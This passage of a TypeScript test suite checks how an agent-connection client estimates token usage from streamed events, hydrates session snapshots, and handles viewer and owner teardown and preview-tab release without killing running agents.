      type: "usage_update",
      used: 10,
      size: 100,
      received_at: 1_100,
    })

    expect(getPublishedRequestUsage(conversationId)).toEqual({
      outputTokens: 2,
      generationMs: 1_000,
      tps: 2,
      sampleCount: 1,
      estimatedSampleCount: 1,
    })
    expect(h.store!.getConnection(TAB)?.usage).toEqual({ used: 10, size: 100 })
  })

  it("uses ingest stamps when output and boundary share one replay frame", async () => {
    const conversationId = 4_208
    const handlers = await connectCodex(conversationId)
    const reducerNow = vi.spyOn(performance, "now").mockReturnValue(50_000)

    try {
      act(() => {
        handlers.onReplay(
          [
            {
              seq: 2,
              connection_id: "spawned-conn",
              type: "content_delta",
              text: "abcd",
              received_at: 100,
            },
            {
              seq: 3,
              connection_id: "spawned-conn",
              type: "usage_update",
              used: 10,
              size: 100,
              received_at: 1_100,
            },
          ],
          3
        )
      })
    } finally {
      reducerNow.mockRestore()
    }

    expect(getPublishedRequestUsage(conversationId)).toMatchObject({
      outputTokens: 2,
      generationMs: 1_000,
      tps: 2,
      sampleCount: 1,
      estimatedSampleCount: 1,
    })
  })

  it("does not settle boundaries before output or duplicate boundaries", async () => {
    const conversationId = 4_202
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "abcd",
      received_at: 200,
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 2,
      size: 100,
      received_at: 1_200,
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 2,
      size: 100,
      received_at: 1_300,
    })

    expect(getPublishedRequestUsage(conversationId).sampleCount).toBe(1)
  })

  it("processes exact usage first and suppresses its matching estimate", async () => {
    const conversationId = 4_203
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "a".repeat(400),
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "request_usage",
      output_tokens: 77,
      received_at: 1_100,
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 77,
      size: 100_000,
      received_at: 1_101,
    })

    expect(getPublishedRequestUsage(conversationId)).toEqual({
      outputTokens: 77,
      generationMs: 1_000,
      tps: 77,
      sampleCount: 1,
      estimatedSampleCount: 0,
    })
  })

  it("settles exact usage after 10 to 12 to 3 retracts visible output to zero", async () => {
    const conversationId = 4_209
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "reconciled-tool",
      title: "terminal",
      kind: "execute",
      status: "in_progress",
      content: null,
      raw_input: "a".repeat(40),
      raw_input_is_model_authored: true,
      raw_output: null,
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "request_usage",
      output_tokens: 10,
      received_at: 1_100,
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 10,
      size: 100_000,
      received_at: 1_101,
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "tool_call_update",
      tool_call_id: "reconciled-tool",
      title: null,
      status: "in_progress",
      content: null,
      raw_input: "a".repeat(48),
      raw_input_is_model_authored: true,
      raw_output: null,
      received_at: 2_000,
    })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "tool_call_update",
      tool_call_id: "reconciled-tool",
      title: null,
      status: "in_progress",
      content: null,
      raw_input: "b".repeat(12),
      raw_input_is_model_authored: true,
      raw_output: null,
      received_at: 2_100,
    })

    await act(async () => {
      await new Promise((resolve) => setTimeout(resolve, 300))
    })
    expect(h.store!.getConnection(TAB)?.requestEstimator).toMatchObject({
      startedAt: 2_000,
      visibleTokens: 0,
    })

    emitAcpEvent(handlers, {
      seq: 7,
      connection_id: "spawned-conn",
      type: "request_usage",
      output_tokens: 7,
      received_at: 3_000,
    })
    emitAcpEvent(handlers, {
      seq: 8,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 17,
      size: 100_000,
      received_at: 3_001,
    })

    expect(getPublishedRequestUsage(conversationId)).toEqual({
      outputTokens: 17,
      generationMs: 2_000,
      tps: 8.5,
      sampleCount: 2,
      estimatedSampleCount: 0,
    })
    expect(h.store!.getConnection(TAB)?.requestEstimator?.startedAt).toBeNull()
  })

  it("ignores a late exact Codex sample before new output", async () => {
    const conversationId = 4_204
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "abcd",
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
      received_at: 1_100,
    })
    const before = getPublishedRequestUsage(conversationId)
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "request_usage",
      output_tokens: 999,
      received_at: 1_200,
    })

    expect(getPublishedRequestUsage(conversationId)).toBe(before)
  })

  it("counts root thinking, plan text, and only explicitly authored tool input", async () => {
    const conversationId = 4_205
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "thinking",
      text: "a".repeat(40),
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "plan_update",
      entries: [
        { content: "b".repeat(40), priority: "medium", status: "pending" },
      ],
      received_at: 200,
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "synthetic",
      title: "edit",
      kind: "edit",
      status: "pending",
      content: null,
      raw_input: "c".repeat(400),
      raw_output: null,
      received_at: 300,
    })
    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "tool_call",
      tool_call_id: "authored",
      title: "terminal",
      kind: "execute",
      status: "pending",
      content: null,
      raw_input: "d".repeat(40),
      raw_input_is_model_authored: true,
      raw_output: null,
      received_at: 400,
    })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
      received_at: 1_100,
    })

    expect(getPublishedRequestUsage(conversationId).outputTokens).toBe(56)
  })

  it("excludes parented subagent output", async () => {
    const conversationId = 4_206
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "a".repeat(400),
      parent_tool_use_id: "parent-tool",
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
      received_at: 1_100,
    })

    expect(getPublishedRequestUsage(conversationId).sampleCount).toBe(0)
  })

  it("starts the second request after tool time instead of including the gap", async () => {
    const conversationId = 4_207
    const handlers = await connectCodex(conversationId)
    for (const event of [
      {
        seq: 2,
        type: "content_delta" as const,
        text: "abcd",
        received_at: 100,
      },
      {
        seq: 3,
        type: "usage_update" as const,
        used: 1,
        size: 100,
        received_at: 1_100,
      },
      {
        seq: 4,
        type: "tool_call_update" as const,
        tool_call_id: "tool",
        title: null,
        status: "completed",
        content: null,
        raw_input: null,
        raw_output: "result",
        received_at: 8_000,
      },
      {
        seq: 5,
        type: "content_delta" as const,
        text: "efgh",
        received_at: 10_000,
      },
      {
        seq: 6,
        type: "usage_update" as const,
        used: 2,
        size: 100,
        received_at: 11_000,
      },
    ]) {
      emitAcpEvent(handlers, {
        connection_id: "spawned-conn",
        ...event,
      })
    }

    await act(async () => {
      await new Promise((resolve) => setTimeout(resolve, 300))
    })
    expect(getPublishedRequestUsage(conversationId)).toMatchObject({
      sampleCount: 2,
      generationMs: 2_000,
      estimatedSampleCount: 2,
    })
  })
})

describe("request estimator hydration", () => {
  it("preserves active state for a stale snapshot", async () => {
    const conversationId = 4_301
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "abcd",
      received_at: 100,
    })

    h.denormalizeSnapshot.mockReturnValue(
      estimatorSnapshotPatch({ eventSeq: 1, conversationId })
    )
    hydrateSnapshot(handlers, {
      event_seq: 1,
    } as unknown as LiveSessionSnapshot)
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
      received_at: 1_100,
    })

    expect(getPublishedRequestUsage(conversationId).sampleCount).toBe(1)
  })

  it("accepted hydration clears the ledger and seeds unchanged plan/tool input", async () => {
    const conversationId = 4_302
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "abcd",
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
      received_at: 1_100,
    })
    expect(getPublishedRequestUsage(conversationId).estimatedSampleCount).toBe(
      1
    )

    h.denormalizeSnapshot.mockReturnValue(
      estimatorSnapshotPatch({
        eventSeq: 4,
        conversationId,
        liveMessage: {
          id: "hydrated-live",
          role: "assistant",
          startedAt: Date.now(),
          content: [
            {
              type: "plan",
              entries: [
                {
                  content: "seeded plan",
                  priority: "medium",
                  status: "pending",
                },
              ],
            },
            {
              type: "tool_call",
              info: {
                tool_call_id: "seeded-tool",
                title: "terminal",
                kind: "execute",
                status: "pending",
                content: null,
                raw_input: "seeded args",
                raw_output_chunks: [],
                raw_output_total_bytes: 0,
                locations: null,
                meta: null,
                images: [],
              },
            },
          ],
        },
      })
    )
    hydrateSnapshot(handlers, {
      event_seq: 4,
    } as unknown as LiveSessionSnapshot)

    expect(getPublishedRequestUsage(conversationId)).toEqual(
      EMPTY_REQUEST_USAGE
    )

    emitAcpEvent(handlers, {
      seq: 5,
      connection_id: "spawned-conn",
      type: "tool_call_update",
      tool_call_id: "seeded-tool",
      title: null,
      status: "in_progress",
      content: null,
      raw_input: "seeded args",
      raw_input_is_model_authored: true,
      raw_output: null,
      received_at: 2_000,
    })
    emitAcpEvent(handlers, {
      seq: 6,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 2,
      size: 100,
      received_at: 3_000,
    })
    expect(getPublishedRequestUsage(conversationId).sampleCount).toBe(0)

    emitAcpEvent(handlers, {
      seq: 7,
      connection_id: "spawned-conn",
      type: "tool_call_update",
      tool_call_id: "seeded-tool",
      title: null,
      status: "in_progress",
      content: null,
      raw_input: "seeded args plus new model text",
      raw_input_is_model_authored: true,
      raw_output: null,
      received_at: 4_000,
    })
    emitAcpEvent(handlers, {
      seq: 8,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 3,
      size: 100,
      received_at: 5_000,
    })
    expect(getPublishedRequestUsage(conversationId)).toMatchObject({
      sampleCount: 1,
      estimatedSampleCount: 1,
    })
  })

  it.each([
    { type: "turn_attempt_rollback" as const, attempt: 1 },
    { type: "status_changed" as const, status: "connected" as const },
  ])("discards unsettled output on $type", async (resetEvent) => {
    const conversationId =
      resetEvent.type === "turn_attempt_rollback" ? 4_303 : 4_304
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "unsettled output",
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      received_at: 200,
      ...resetEvent,
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
      received_at: 1_100,
    })

    expect(getPublishedRequestUsage(conversationId).sampleCount).toBe(0)
  })

  it("new prompting state clears the prior ledger and active request", async () => {
    const conversationId = 4_305
    const handlers = await connectCodex(conversationId)
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "content_delta",
      text: "abcd",
      received_at: 100,
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "usage_update",
      used: 1,
      size: 100,
      received_at: 1_100,
    })
    emitAcpEvent(handlers, {
      seq: 4,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
      received_at: 2_000,
    })

    expect(getPublishedRequestUsage(conversationId)).toEqual(
      EMPTY_REQUEST_USAGE
    )
  })
})

/** The fields every mocked `denormalizeSnapshot` patch carries — an idle,
 *  error-free snapshot of the "spawned-conn" connection. */
function snapshotBase() {
  return {
    connectionId: "spawned-conn",
    status: "connected",
    hasPrompted: false,
    sessionId: null,
    modes: null,
    configOptions: null,
    availableCommands: null,
    usage: null,
    promptSuggestion: null as string | null,
    remoteControl: null as { session_url: string | null } | null,
    liveMessage: null,
    pendingPermission: null,
    pendingAskQuestion: null,
    pendingUserMessage: null,
    promptCapabilities: null,
    selectorsReady: false,
    supportsFork: false,
    configStale: false,
    configStaleKind: null,
    backgroundOutstanding: 0,
    backgroundTasks: [],
    activeDelegations: [],
    delegatedChildren: [],
    lastError: null as string | null,
    lastErrorCode: null as string | null,
    lastErrorLevel: "error",
    snapshotTruncation: null,
  }
}

describe("AcpConnectionsProvider cross-client viewer lifecycle", () => {
  it("attaches as a viewer (no spawn) when a live connection is discovered", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 5,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    // Discovery ran for the conversation (with the sessionId + agentType
    // fallback), and we attached to the owner's connection instead of spawning.
    expect(h.acpFindConnectionForConversation).toHaveBeenCalledWith(
      42,
      "sess-1",
      "claude_code"
    )
    expect(h.acpConnect).not.toHaveBeenCalled()
    // COLD attach: a viewer has applied no prior events, so it must request a
    // full snapshot (sinceSeq undefined) — NOT the discovered event_seq, which
    // could yield only a post-cursor replay and miss all earlier live state.
    expect(h.attach).toHaveBeenCalledWith(
      "owner-conn",
      { sinceSeq: undefined },
      expect.anything()
    )
  })

  it("spawns + owns when no live connection is discovered", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    expect(h.acpFindConnectionForConversation).toHaveBeenCalledWith(
      42,
      "sess-1",
      "claude_code"
    )
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.attach).toHaveBeenCalledWith(
      "spawned-conn",
      expect.anything(),
      expect.anything()
    )
  })

  it("a SECOND local surface joins the connection this client owns instead of spawning another agent", async () => {
    // The canvas expands a conversation that is already open in a workspace
    // tab. Two surfaces, two contextKeys, ONE agent process: the second must
    // take the viewer path exactly like a second browser client does.
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    // Discovery now finds the connection THIS client owns under `TAB`.
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 3,
    })
    await act(async () => {
      await h.actions!.connect(
        "canvas-node-7",
        "claude_code",
        "/tmp/x",
        "sess-1",
        42
      )
    })

    // No second spawn, and the new surface is a non-owning viewer — so its
    // teardown detaches instead of killing the tab's agent.
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
    expect(h.store!.getConnection("canvas-node-7")?.isViewer).toBe(true)
    expect(h.store!.getConnection(TAB)?.isViewer).toBe(false)
  })

  it("never demotes a surface to a viewer of its OWN connection", async () => {
    // The guard this narrowing had to preserve: re-connecting the same key
    // must not turn its owner entry into a viewer, or nothing would ever
    // `acpDisconnect` and the agent process would leak.
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })

    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "spawned-conn",
      event_seq: 3,
    })
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-2", 42)
    })

    expect(h.store!.getConnection(TAB)?.isViewer).toBe(false)
  })

  it("skips discovery entirely when no persisted conversationId is given", async () => {
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1")
    })

    expect(h.acpFindConnectionForConversation).not.toHaveBeenCalled()
    expect(h.acpConnect).toHaveBeenCalledTimes(1)
  })

  it("viewer teardown detaches WITHOUT acpDisconnect (never kills the owner's agent)", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).not.toHaveBeenCalled()

    await act(async () => {
      await h.actions!.disconnect(TAB)
    })

    // The critical safety property: a viewer must never disconnect the backend
    // connection — it belongs to another client.
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("replacing a viewer (changed params) detaches WITHOUT acpDisconnect", async () => {
    // A re-connect at the same tab with a different workingDir releases the
    // observer alias and runs the own_or_observe handoff settle poll. While
    // the prior owner connection is still live, handoff re-attaches as viewer
    // and must NEVER acpDisconnect the owner's connection.
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    vi.useFakeTimers()
    try {
      let pending!: Promise<void>
      await act(async () => {
        pending = h.actions!.connect(
          TAB,
          "claude_code",
          "/tmp/other",
          "sess-1",
          42
        )
      })
      // Full handoff settle schedule: [0, 300, 700, 1500, 2500]
      await act(async () => {
        await vi.advanceTimersByTimeAsync(0)
        await vi.advanceTimersByTimeAsync(300)
        await vi.advanceTimersByTimeAsync(700)
        await vi.advanceTimersByTimeAsync(1500)
        await vi.advanceTimersByTimeAsync(2500)
        await pending
      })
    } finally {
      vi.useRealTimers()
    }

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("owner teardown DOES acpDisconnect its own connection", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()

    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    expect(h.acpConnect).toHaveBeenCalledTimes(1)

    await act(async () => {
      await h.actions!.disconnect(TAB)
    })

    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", {
      origin: "explicit_user",
    })
  })

  it("labels provider cleanup, disconnectAll, idle reap, and supersession", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue(null)

    const provider = await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/repo")
    })
    h.acpDisconnect.mockClear()
    provider.unmount()
    expect(h.acpDisconnect).toHaveBeenCalledWith(
      "spawned-conn",
      expect.objectContaining({ origin: "provider_unmount" })
    )

    h.acpDisconnect.mockClear()
    vi.useFakeTimers()
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/repo")
      await h.actions!.disconnectAll()
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith(
      "spawned-conn",
      expect.objectContaining({ origin: "disconnect_all" })
    )

    h.acpDisconnect.mockClear()
    await act(async () => {
      await h.actions!.connect(TAB, "codex", "/repo")
      await h.actions!.connect(TAB, "claude_code", "/other")
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith(
      "spawned-conn",
      expect.objectContaining({ origin: "connection_superseded" })
    )

    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    h.acpDisconnect.mockClear()
    await act(async () => {
      await vi.advanceTimersByTimeAsync(121_000)
    })
    vi.useRealTimers()
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", true)
  })

  it("desktop viewer torn down DURING snapshot fetch does not seed delegations or route", async () => {
    // Desktop firehose path (no EventStream). If the viewer's tab disconnects
    // while acpGetSessionSnapshot is in flight, the resumed attach must NOT
    // hydrate / seed child delegation streams / install reverse-map routing for
    // a viewer that no longer exists.
    h.eventStreamValue = null
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    let resolveSnapshot: (v: unknown) => void = () => {}
    h.acpGetSessionSnapshot.mockImplementation(
      () =>
        new Promise((res) => {
          resolveSnapshot = res
        })
    )
    await mountProvider()

    // Start the viewer connect; it suspends on the pending snapshot AFTER
    // dispatching CONNECTION_CREATED (the entry now exists in the store).
    let connectPromise: Promise<void> | undefined
    await act(async () => {
      connectPromise = h.actions!.connect(TAB, "claude_code", "/tmp/x", "s", 42)
    })
    // Tear the viewer down while the snapshot is still in flight.
    await act(async () => {
      await h.actions!.disconnect(TAB)
    })
    // Snapshot resolves only AFTER teardown; the resumed attach must bail.
    await act(async () => {
      resolveSnapshot({ connection_id: "owner-conn" })
      await connectPromise
    })

    expect(h.buildDelegationSeedEnvelopes).not.toHaveBeenCalled()
    // And teardown never killed the owner's connection.
    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })
})

// Single-clicking a sidebar conversation opens a PREVIEW tab; the next
// single-click replaces it. That release must never end a turn the user only
// clicked in to watch — an owner's acpDisconnect kills the agent CLI mid-turn,
// which the agent writes into its transcript as an interrupted request.
describe("AcpConnectionsProvider preview-tab release (disconnectIfIdle)", () => {
  async function connectOwner(): Promise<AttachHandlers> {
    h.acpFindConnectionForConversation.mockResolvedValue(null)
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    return latestAttachHandlers()
  }

  it("keeps a PROMPTING owner alive when its preview tab is replaced", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
    // Left in the store, still streaming: the idle sweep reclaims it once the
    // turn settles (the tab is gone, so nothing else keeps it alive).
    expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
  })

  describe("a turn that finishes after its tab went away", () => {
    // No tab owns TAB any more — the notification is the only way the user
    // learns this turn finished, so it must still say which session it was,
    // not name the window's active folder ("x").
    function seedConversation(id: number, externalId: string) {
      useAppWorkspaceStore.setState({
        allFolders: [
          { id: 7, name: "api", alias: null, kind: "regular" },
        ] as unknown as FolderDetail[],
        conversations: [
          {
            id,
            folder_id: 7,
            title: "Fix the flaky upload test",
            agent_type: "claude_code",
            external_id: externalId,
          },
        ] as unknown as DbConversationSummary[],
      })
    }

    async function finishTurnAfterRelease(
      handlers: AttachHandlers,
      seq: number
    ) {
      emitAcpEvent(handlers, {
        seq,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "prompting",
      })
      await act(async () => {
        await h.actions!.disconnectIfIdle(TAB)
      })
      h.notifyDesktop.mockClear()
      emitAcpEvent(handlers, {
        seq: seq + 1,
        connection_id: "spawned-conn",
        type: "turn_complete",
        session_id: "sess-1",
        stop_reason: "end_turn",
        mark_awaiting_reply: true,
      })
    }

    const namesTheSession = () =>
      expect(h.notifyDesktop).toHaveBeenCalledWith(
        "turn_complete",
        expect.objectContaining({
          title: "Fix the flaky upload test",
          redactedTitle: "api - Codeg",
          body: "api · notificationTurnComplete(agent=Claude Code)",
        })
      )

    afterEach(() => {
      resetAppWorkspaceStore()
    })

    it("names the conversation it connected to, even after a /clear", async () => {
      // Claude `/clear` re-points the row at its new transcript while the ACP
      // session keeps its id: the two no longer match, the row id still does.
      seedConversation(42, "transcript-after-clear")
      const handlers = await connectOwner()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "session_started",
        session_id: "sess-1",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "transcript_rolled_over",
        transcript_id: "transcript-after-clear",
      })

      await finishTurnAfterRelease(handlers, 3)

      namesTheSession()
    })

    it("names a new conversation by the row its first send linked", async () => {
      seedConversation(43, "sess-1")
      h.acpFindConnectionForConversation.mockResolvedValue(null)
      await mountProvider()
      await act(async () => {
        // A draft connects before it has a row.
        await h.actions!.connect(TAB, "claude_code", "/tmp/x")
      })
      const handlers = latestAttachHandlers()
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "conversation_linked",
        conversation_id: 43,
        folder_id: 7,
      })

      await finishTurnAfterRelease(handlers, 2)

      namesTheSession()
    })
  })

  it("keeps an owner with outstanding background work alive", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    // Turn is over, but launched sub-agents / background shells are not:
    // disconnecting would kill the agent CLI and that work with it.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "background_activity",
      session_id: "sess-1",
      turns: [],
      outstanding: 1,
      settled: [],
      watermark: 0,
    })
    expect(h.store!.getConnection(TAB)?.backgroundOutstanding).toBe(1)

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  // The transcript watcher only counts work that leaves a Claude transcript
  // trace. A codex background terminal (or a Claude Monitor task) is announced
  // on the AIR async-task channel and nowhere else, so the watcher's count stays
  // 0 while it runs — the gate has to read the task table as well.
  it("keeps an owner alive while an AIR async task is still running", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: {
        task_id: "call_bg_1",
        spawned: true,
        name: "npm run dev",
        task_type: "shell",
        can_stop: true,
      },
    })
    expect(h.store!.getConnection(TAB)?.backgroundOutstanding).toBe(0)

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()

    // Settled, it is an idle owner like any other.
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "async_task",
      delta: { task_id: "call_bg_1", spawned: false, state: "completed" },
    })
    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", {
      origin: "explicit_user",
    })
  })

  it("keeps an owner alive while Remote Control is on", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "remote_control",
      remote_control: { session_url: "https://claude.ai/code/session_01" },
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  // Ending a parent cancels every codeg sub-agent it has in flight, and an
  // async delegation keeps running after the parent's turn is over.
  it("keeps the parent of a running delegation alive until it completes", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "delegation_child_running",
      child_connection_id: "child-conn",
      running: true,
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })
    expect(h.acpDisconnect).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "delegation_child_running",
      child_connection_id: "child-conn",
      running: false,
    })
    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })
    expect(h.acpDisconnect).toHaveBeenCalledWith("spawned-conn", {
      origin: "explicit_user",
    })
  })

  // A client that attaches mid-delegation (a reload, a second window) never
  // sees the one-shot running frame; the snapshot is how it learns. This one
  // has no card, so `activeDelegations` doesn't name it.
  it("learns a running delegation from the snapshot", async () => {
    const handlers = await connectOwner()
    h.denormalizeSnapshot.mockReturnValue({
      ...snapshotBase(),
      eventSeq: 5,
      delegatedChildren: ["child-conn"],
    })
    hydrateSnapshot(handlers, {
      event_seq: 5,
    } as unknown as LiveSessionSnapshot)

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).not.toHaveBeenCalled()
  })

  it("disconnects an IDLE owner right away (the reclaim this release exists for)", async () => {
    const handlers = await connectOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "connected",
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    expect(h.acpDisconnect).toHaveBeenCalledWith(
      "spawned-conn",
      expect.objectContaining({ origin: "explicit_user" })
    )
    expect(h.store!.getConnection(TAB)).toBeUndefined()
  })

  it("detaches a mid-turn VIEWER without killing the owner's agent", async () => {
    h.acpFindConnectionForConversation.mockResolvedValue({
      connection_id: "owner-conn",
      event_seq: 0,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "claude_code", "/tmp/x", "sess-1", 42)
    })
    emitAcpEvent(latestAttachHandlers(), {
      seq: 1,
      connection_id: "owner-conn",
      type: "status_changed",
      status: "prompting",
    })

    await act(async () => {
      await h.actions!.disconnectIfIdle(TAB)
    })

    // A viewer never owns the backend process, so busy or not it detaches —
